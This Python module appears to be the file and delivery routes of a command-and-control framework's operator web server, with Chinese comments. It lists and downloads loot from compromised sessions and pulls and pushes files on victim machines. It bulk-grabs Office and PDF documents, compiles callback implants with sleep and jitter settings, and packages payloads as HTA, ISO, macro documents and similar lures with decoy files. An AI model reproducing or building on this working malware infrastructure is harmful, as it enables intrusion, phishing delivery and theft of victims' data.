# -*- coding: utf-8 -*-
"""文件与投递路由：loot / payloads / bait / deliver / share / ls / pull / push /
grab / collect / upload，以及三个实现辅助 _ls / _upload / _deliver。"""
import base64
import hashlib
import hmac
import io
import ipaddress
import json
import os
import re
import select
import shutil
import socket
import struct
import threading
import time
import urllib.parse
import zipfile

from ...common import codec
from ...common.protocol import MSG_STREAM, envelope, now_ms
from .common import (BodyError, SERVER_DIR, _classify_payload, _confine,
                     _ct_eq, _int, _jsonable, _local_ips, _payload_sizes,
                     _tag8, _txt, _v2_caps_for, _v2_command_groups, _v2_commands)


class FileRoutesMixin:
    def _route_files(self, h, method, path, qs):
        if path == "/api/loot":
            return self._route_loot_list(h)
        if path.startswith("/api/loot/"):
            return self._route_loot_item(h, method, path, qs)
        if path == "/api/ls" and method == "POST":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            return self._ls(h, body)
        if path.startswith("/api/bait/"):
            return self._route_bait_delete(h, method, path)
        if path.startswith("/api/payloads/"):
            return self._route_payload_item(h, method, path, qs)
        if path == "/api/payloads":
            return self._route_payload_list(h)
        if path == "/api/deliver/kinds" and method == "GET":
            return self._route_deliver_kinds(h)
        if path == "/api/bait" and method == "GET":
            return self._route_bait_list(h)
        if path == "/api/upload" and method == "POST":
            return self._upload(h, h._body())
        if path == "/api/deliver" and method == "POST":
            return self._deliver(h, h._body())
        if path == "/api/share" and method == "POST":
            return self._route_share(h)
        if path in ("/api/pull", "/api/push", "/api/grab", "/api/collect") and method == "POST":
            return self._route_transfer(h, path)
        return None

    def _route_loot_list(self, h):
        from .. import transfer
        return h._send(200, {"loot": transfer.list_loot(self.server)})

    def _route_loot_item(self, h, method, path, qs):
        srv = self.server
        name = urllib.parse.unquote(path[len("/api/loot/"):])
        from .. import transfer
        try:
            fp = transfer.loot_path(srv, name)
        except transfer.TransferError as exc:
            return h._send(404, {"error": str(exc)})

        if method == "DELETE":
            # 文件可能已被另一个操作员/清理脚本删掉，或正被下载占用
            # （Windows 上会 PermissionError）。删失败不该变成 500
            # 操作员看到的是「点删除没反应，还弹个红字」，而实际状态
            # 是「本来就没有了」。
            try:
                if os.path.isdir(fp):
                    import shutil
                    shutil.rmtree(fp, ignore_errors=True)
                else:
                    os.remove(fp)
            except FileNotFoundError:
                pass
            except OSError as exc:
                return h._send(400, {"error": "删除失败: %s" % exc})
            return h._send(200, {"ok": True})

        if os.path.isdir(fp) or (qs.get("zip") or ["0"])[0] in ("1", "true"):
            # 目录 / 显式要 zip：内存里打一个包再吐出去，不落临时文件
            import io
            import zipfile
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
                if os.path.isdir(fp):
                    for root, _dirs, files in os.walk(fp):
                        for f in files:
                            full = os.path.join(root, f)
                            rel = os.path.relpath(full, fp)
                            zf.write(full, rel.replace(os.sep, "/"))
                else:
                    zf.write(fp, os.path.basename(fp))
            blob = buf.getvalue()
            fname = os.path.basename(fp.rstrip("\\/")) + ".zip"
            return h._stream(blob, fname)
        else:
            # 单文件下载走流式，理由同 /dl/：loot 包可能很大。
            if not os.path.isfile(fp):
                return h._send(404, {"error": "文件不存在"})
            return h._stream_path(fp, os.path.basename(fp))

    def _route_bait_delete(self, h, method, path):
        bdir = os.path.join(os.path.dirname(self.cfg.path), "payloads", "_bait")
        name = os.path.basename(urllib.parse.unquote(path[len("/api/bait/"):]))
        fp = os.path.join(bdir, name)
        if method != "DELETE":
            return h._send(405, {"error": "只支持 DELETE"})
        if not name or not os.path.isfile(fp):
            return h._send(404, {"error": "诱饵不存在: %s" % name})
        try:
            os.remove(fp)
        except OSError as exc:
            return h._send(500, {"error": "删除失败: %s" % exc})
        return h._send(200, {"deleted": name})

    def _route_payload_item(self, h, method, path, qs):
        pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        name = os.path.basename(urllib.parse.unquote(path[len("/api/payloads/"):]))
        fp = os.path.join(pdir, name)
        # ?purge=1：只删不传。
        #
        # 前端下载改成 fetch + Blob 之后，字节已经在页面里拿到了，
        # 此时它只需要「通知服务器删副本」。如果还复用带 body 的下载
        # 接口，就会把整份产物再传一遍（白耗一遍带宽），而且第二次
        # 传输失败还会被误判成「下载失败」。所以拆出一个纯删除动作。
        #
        # 与 ?delete=1 的区别：
        #   ?purge=1   现在就删（前端已确认拿到字节）
        #   ?delete=1  传完字节后按 grace 排期删（兼容旧的 <a download> 用法）
        if (qs.get("purge") or ["0"])[0] in ("1", "true", "yes"):
            if not name or not os.path.isfile(fp):
                return h._send(404, {"error": "载荷不存在: %s" % name})
            self.cancel_delete(fp)
            try:
                os.remove(fp)
            except OSError as exc:
                return h._send(500, {"error": "删除失败: %s" % exc})
            return h._send(200, {"deleted": name})
        if not name or not os.path.isfile(fp):
            return h._send(404, {"error": "载荷不存在: %s" % name})
        ok = h._stream_path(fp, name)
        # ?delete=1：取走后在宽限期结束时删掉服务端副本。
        # 语义是「服务器只当构建机，产物不该长期留盘」。
        #
        # 不能写完 socket 立刻删。迅雷/IDM 这类下载器接管 <a download>
        # 后会自己再发一次甚至多次分段请求，首次响应写完就 unlink 的话
        # 那一轮撞 404，而服务器上文件已经没了。
        # 所以只安排删除，真正 unlink 交给 schedule_delete 的定时器，
        # 宽限期内再被取一次就重置倒计时。
        # 删的是磁盘副本，不影响 build 记录：植入体连回时校验
        # (server_pub, build_token)，与磁盘文件无关。
        #
        # ok=False 表示客户端中途断了，字节没送达。此时不排期删除：
        # 操作员手上没有产物，服务端还把它删了就是凭空消失。
        if ok and (qs.get("delete") or ["0"])[0] in ("1", "true", "yes"):
            # 夹到 5..3600 秒。裸 int() 对 ?grace=abc 会抛 ValueError
            # 冒到 dispatch 变成 500（而这是操作员手输的参数，不是
            # 服务端错误）；负数和 0 会让定时器立刻触发，等价于
            # 「文件刚发完就被删」。
            delay = _int((qs.get("grace") or ["120"])[0], 120, 5, 3600)
            self.schedule_delete(fp, delay)
        else:
            # 不带 delete 的请求说明有人还想保留它（例如列表里点下载），
            # 顺手撤掉之前排的删除任务，避免「我明明点了下载却还是没了」。
            self.cancel_delete(fp)
        return

    def _route_payload_list(self, h):
        pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        items = []
        if os.path.isdir(pdir):
            for n in sorted(os.listdir(pdir)):
                fp = os.path.join(pdir, n)
                if not os.path.isfile(fp):
                    continue
                # 操作员上传的文件（up_ 前缀）保留原扩展名，可能不是
                # exe/pyz/apk，但既然是他自己选的载荷，就该出现在列表里。
                if not (n.lower().endswith((".exe", ".py", ".apk"))
                        or n.lower().startswith("up_")):
                    continue
                st = os.stat(fp)
                meta = _classify_payload(n, st.st_size)
                # st_mtime 是 float，某些文件系统（FAT32 / 网络盘 /
                # 时间戳被写坏的产物）会返回 inf 或 NaN，int() 直接
                # 抛 OverflowError / ValueError，整个 /api/payloads
                # 变 500，下拉框空白。夹到合理区间兜住。
                mt = st.st_mtime
                if not (mt == mt) or mt in (float("inf"), float("-inf")):
                    mt = 0
                items.append({"name": n, "path": fp, "size": st.st_size,
                              "mtime": int(mt), **meta})
        # 排序：可用的在前，同组内新的在前，操作员打开下拉第一眼
        # 就该看到「能直接用的那几个」，而不是测试残留。
        items.sort(key=lambda x: (x["junk"], -x["mtime"]))
        return h._send(200, {"payloads": items, "dir": pdir})

    def _route_deliver_kinds(self, h):
        from .. import delivery
        return h._send(200, {
            "kinds": [{"kind": k, "desc": v}
                      for k, v in delivery.KINDS.items()],
            "groups": [{"title": t,
                        "items": [{"kind": k, "title": n, "hint": d}
                                  for k, n, d in items]}
                       for t, items in delivery.GROUPS],
        })

    def _route_bait_list(self, h):
        bdir = os.path.join(os.path.dirname(self.cfg.path), "payloads", "_bait")
        files = []
        if os.path.isdir(bdir):
            for n in sorted(os.listdir(bdir)):
                fp = os.path.join(bdir, n)
                if os.path.isfile(fp):
                    files.append({"name": n, "size": os.path.getsize(fp)})
        return h._send(200, {"files": files, "dir": bdir})

    def _route_share(self, h):
        body = h._body()
        name = body.get("name") or ""
        if not name:
            return h._send(400, {"error": "缺少 name"})
        base = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        fp = os.path.join(base, os.path.basename(name))
        if not os.path.isfile(fp):
            # 允许只传主干名（yj_win_ol），自动补后缀。
            # 构建响应里 name 是不带后缀的，操作员拿它来换链接是
            # 最自然的用法；只认全名会回一个看起来像「文件没了」的
            # 404，实际只是少打了 .exe。
            for ext in (".exe", ".py", ".apk", ".dll", ".bin"):
                cand = os.path.join(base, os.path.basename(name) + ext)
                if os.path.isfile(cand):
                    fp = cand
                    name = os.path.basename(cand)
                    break
        if not os.path.isfile(fp):
            return h._send(404, {"error": "产物不存在: %s" % name})
        # 按后缀判形态。原来只区分 .py / 其他，APK 会被当成 Windows
        # 产物、套上 powershell 一行命令，在安卓上完全不可执行。
        low = name.lower()
        if low.endswith(".apk"):
            kind = "android"
        elif low.endswith(".py"):
            kind = "linux"
        else:
            kind = "windows"
        res = {"name": name, "size": os.path.getsize(fp)}
        res.update(self._attach_oneliner(h, {"path": fp}, kind))
        return h._send(200, _jsonable(res))

    def _route_transfer(self, h, path):
        srv = self.server
        if path == "/api/pull":
            body = h._body()
            if not body.get("session") or not body.get("path"):
                return h._send(400, {"error": "缺少 session / path"})
            from .. import transfer
            try:
                r = transfer.fetch_remote(srv, body["session"], body["path"],
                                          name=body.get("name") or None,
                                          timeout=_int(body.get("timeout"), 180, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))
        if path == "/api/push":
            body = h._body()
            if not body.get("session") or not body.get("remote"):
                return h._send(400, {"error": "缺少 session / remote"})
            from .. import transfer
            try:
                r = transfer.push_local(srv, body["session"],
                                        body.get("local") or "",
                                        body["remote"],
                                        timeout=_int(body.get("timeout"), 180, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))
        if path == "/api/grab":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            from .. import transfer
            try:
                r = self._grab_dispatch(srv, body)
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))
        if path == "/api/collect":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            from .. import transfer
            try:
                r = transfer.collect_report(
                    srv, body["session"],
                    scope=body.get("scope") or "basic",
                    timeout=_int(body.get("timeout"), 300, 5, 3600),
                    save=bool(body.get("save", True)))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))
        return None

    @staticmethod
    def _grab_dispatch(srv, body):
        from .. import transfer
        sess = srv.registry.get(body["session"])
        meta = (sess.meta or {}) if sess is not None else {}
        lang = str(meta.get("lang") or meta.get("track") or "").lower()
        is_android = lang in ("java", "apk", "android") or (
            sess is not None and str(sess.os or "").lower().startswith("android"))
        if is_android:
            path = body.get("root") or body.get("path") or ""
            if not path:
                raise transfer.TransferError("Android 打包需要 root/path 参数")
            return transfer.grab_android(
                srv, body["session"], path,
                timeout=_int(body.get("timeout"), 600, 5, 3600))
        return transfer.grab_and_pull(
            srv, body["session"],
            body.get("patterns") or "*.docx;*.xlsx;*.pdf",
            root=body.get("root") or "",
            max_mb=_int(body.get("max_mb"), 50, 1, 2048),
            timeout=_int(body.get("timeout"), 600, 5, 3600))

    def _deliver(self, h, body):
        """网页端一键生成投递形态（hta/iso/docm/...）。

        与 CLI 的 `deliver` 子命令同源，都是调 delivery.deliver()。
        区别只在载荷来源：网页端要么复用 payloads 目录里已有的 exe，
        要么现场编一个 C#（3-8 秒，可接受）；Python 轨要 1-2 分钟，
        走同步 HTTP 请求会顶到浏览器超时，所以不在这里提供。
        """
        srv = self.server
        kind = (body.get("kind") or "hta").lower()

        from .. import delivery
        if kind not in delivery.KINDS:
            return h._send(400, {"error": "不支持的形态: %s" % kind,
                                 "available": sorted(delivery.KINDS)})

        out_dir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        os.makedirs(out_dir, exist_ok=True)

        # 1) 拿载荷 exe
        exe_path = (body.get("exe") or "").strip()
        built = None
        if not exe_path:
            host = (body.get("host") or "").strip()
            # 同样补默认域名。这里原本直接 400，投递面板一旦漏传 host
            # 整条路就断了，而默认域名明明是配置里现成的。
            if not host:
                host = (self.cfg.get("default_payload_host") or "").strip()
            if not host:
                return h._send(400, {"error": "要么选一个已有载荷，要么填主机地址现场编译"})
            lang = (body.get("lang") or "cs").lower()
            if lang != "cs":
                return h._send(400, {"error": "网页端现场编译只支持 cs（C# 约 3-8 秒）；"
                                              "Python 轨耗时 1-2 分钟，请用 CLI 的 deliver"})
            name = (body.get("name") or ("yj_" + os.urandom(3).hex())).strip()
            spec = {
                "name": name,
                "host": host,
                "port": _int(body.get("port"), 8443, 1, 65535),
                "transport": body.get("transport") or "tcp",
                "mode": body.get("mode") or "session",
                "sleep": _int(body.get("sleep"), 5, 1, 86400),
                "jitter": _int(body.get("jitter"), 20, 0, 90),
                "icon": "",
                "console": False,
            }
            if body.get("dns_domain"):
                spec["dns_domain"] = body["dns_domain"]
            from ..cs_builder import build_cs
            try:
                built = build_cs(srv, spec)
            except Exception as exc:
                return h._send(500, {"error": "编译载荷失败: %s" % exc})
            exe_path = built["path"]

        if exe_path:
            # 收敛到 payloads 目录：body 里的 exe 是操作员可控字符串，
            # 早期允许绝对路径直通 → 任意文件读取（把服务器任意文件
            # 打进投递包再下载回来）。见 _confine 的注释。
            confined = _confine(out_dir, exe_path)
            if confined is None:
                return h._send(400, {"error": "非法的载荷路径: %s" % exe_path})
            exe_path = confined
        if not os.path.exists(exe_path):
            return h._send(400, {"error": "载荷不存在: %s" % exe_path})

        # 2) 包成目标形态
        kw = {}
        if kind in ("iso", "img", "zip"):
            kw["vol"] = body.get("vol") or "DATA"
            kw["decoy"] = body.get("decoy") or "资料"
            kw["with_icon"] = True
            kw["kind_icon"] = body.get("icon_kind") or "folder"
            # 诱饵真文件：操作员上传到 payloads/_bait 的原件，原样塞进镜像/压缩包
            bn = (body.get("bait") or "").strip()
            if bn:
                # 同 exe：绝对路径直通等于任意文件读取。
                bp = _confine(os.path.join(out_dir, "_bait"), bn)
                if bp and os.path.isfile(bp):
                    kw["bait"] = bp
        if kind == "url" or kind == "reg":
            if body.get("unc"):
                kw["unc"] = body["unc"]
        if kind == "docm":
            if body.get("cmd"):
                kw["cmd"] = body["cmd"]
        if kind in ("hta", "htm"):
            kw["title"] = body.get("title") or body.get("display") or "文档"

        try:
            res = delivery.deliver(exe_path, out_dir, kind=kind,
                                   name=body.get("display") or None, **kw)
        except Exception as exc:
            return h._send(500, {"error": "生成失败: %s" % exc})

        res["artifact_name"] = os.path.basename(res["artifact"])
        res["payload"] = os.path.basename(exe_path)
        if built:
            res["built"] = {"name": built.get("name"), "size": built.get("size")}
        return h._send(200, _jsonable(res))
